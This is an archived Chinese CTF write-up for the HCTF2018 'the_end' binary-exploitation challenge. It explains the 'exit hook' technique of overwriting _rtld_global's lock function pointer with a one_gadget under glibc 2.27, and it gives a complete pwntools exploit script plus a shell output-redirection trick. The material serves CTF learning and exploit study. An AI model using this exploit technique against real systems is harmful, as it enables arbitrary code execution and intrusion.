---
title: HCTF2018 THE_END(exit hook)
author: kotoriseed
blog_name: kotori的菜园
blog_url: https://kotoriseed.github.io/
source_url: https://kotoriseed.github.io/post/HCTF2018the_end(exit%20hook)
published_at: '2022-03-31'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- 刷题
- tricks
summary: 分析 在buu的环境打的这题。 除了canary以外的保护都开了。 main函数一开始给了sleep函数的真实地址，可以直接拿到libc基址，然后close掉了stdout和stderr。问题不大，getshell过后用'exec
  /b...
license: 版权归原作者所有
content_hash: sha256:746a5d5aac0cbb67c03bd1f5e993578c65bfef306c99339d12b66a6f28b3663d
---

> **原文标题**：HCTF2018 THE_END(exit hook)
> **作者 / 博客**：kotoriseed（[kotori的菜园](https://kotoriseed.github.io/)）
> **原文链接**：<https://kotoriseed.github.io/post/HCTF2018the_end(exit%20hook)>
> **发布日期**：2022-03-31 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 分析

在buu的环境打的这题。

![1648710169526.png](https://le1a-1308465514.cos.ap-shanghai.myqcloud.com/2022/03/31/0b8343e242390.png)

除了canary以外的保护都开了。

![1648710281809.png](https://le1a-1308465514.cos.ap-shanghai.myqcloud.com/2022/03/31/33c11863e4e14.png)

main函数一开始给了sleep函数的真实地址，可以直接拿到libc基址，然后close掉了stdout和stderr。问题不大，getshell过后用'exec /bin/sh 1>&0'重定向一下输出就可以了。

vul非常明显，就是送了5个字节的任意写，由于这题got表不可改，所以可以在_ IO_2_1_stdout_附近，利用一些现有值，改掉低字节来伪造出一个vtable，然后把setbuf的函数指针改成one_gadget的地址，就能getshell。

改setbuf是因为函数最后调用的exit会用到。

附件我是在github上找的，在连接到远程环境的时候发现buu远程使用的并不是原题的libc2.23，而是后来的libc2.27。在libc2.27中，会对vtable的地址进行检查，而这题的原本解法并不能通过这个检查，而且任意写的机会只有5次，每次一个字节，所以不得不换别的思路做了。

exit函数会调用__run_exit_hand函数，进而调用 _dl_fini， _dl_fini的关键源码如下：

```c
 1 #ifdef SHARED
 2   int do_audit = 0;
 3  again:
 4 #endif
 5   for (Lmid_t ns = GL(dl_nns) - 1; ns >= 0; --ns)
 6     {
 7       /* Protect against concurrent loads and unloads.  */
 8       __rtld_lock_lock_recursive (GL(dl_load_lock));
 9
10       unsigned int nloaded = GL(dl_ns)[ns]._ns_nloaded;
11       /* No need to do anything for empty namespaces or those used for
12      auditing DSOs.  */
13       if (nloaded == 0
14 #ifdef SHARED
15       || GL(dl_ns)[ns]._ns_loaded->l_auditing != do_audit
16 #endif
17       )
18     __rtld_lock_unlock_recursive (GL(dl_load_lock));
```

在_dl_fini的内部又调用了__rtld_lock_recursive，他实际上是一个名叫 _rtld_global的结构体中的一个函数指针，并且在libc2.27中并没有相关的检查机制。

所以我们可以把他劫持了，写入one_gadgets来getshell。

而这种trick就是常说的exit hook。

值得一提的是，_rtld_global在ld文件里，所以在知道了libc基址过后，还需要推算一下ld的基址。

# exp

```python
from pwn import *
context(os='linux', arch='amd64', log_level='debug')
p = process('./the_end')
# p = remote('node4.buuoj.cn', 29971)
elf = ELF('./the_end')
libc = ELF('./libc-2.27.so')
ld = ELF('./ld-2.27.so')

p.recvuntil('0x')
sleep_addr = int(p.recv(12), 16)
libcbase = sleep_addr - libc.symbols['sleep']
ldbase = libcbase + 0x3f1000
rtld_global = ldbase + ld.symbols['_rtld_global']
dl_rtld_lock_recursive = rtld_global + 0xf08
print(hex(libcbase))
print(hex(ldbase))
print(hex(rtld_global))

one = [0x4f2c5, 0x4f322, 0x10a38c]

for i in range(5):
        p.send(p64(dl_rtld_lock_recursive+i))
        p.send(p8(p64(libcbase + one[1])[i]))

# gdb.attach(p, 'b *exit')

'''
vtable = libcbase + 0x3ec758
print(hex(libcbase))

fakevtable = libcbase + 0x3ec690
setbuf = libcbase + 0x3ec6e8

one = [0x4f2c5, 0x4f322, 0x10a38c]

gdb.attach(p)

for i in range(2):
	p.send(p64(vtable+i))
	p.send(p8(p64(fakevtable)[i]))

for i in range(3):
	p.send(p64(setbuf+i))
	p.send(p8(p64(libcbase + one[2])[i]))

# print(hex(libcbase + one[1]))
# gdb.attach(p)
'''

p.interactive()
```
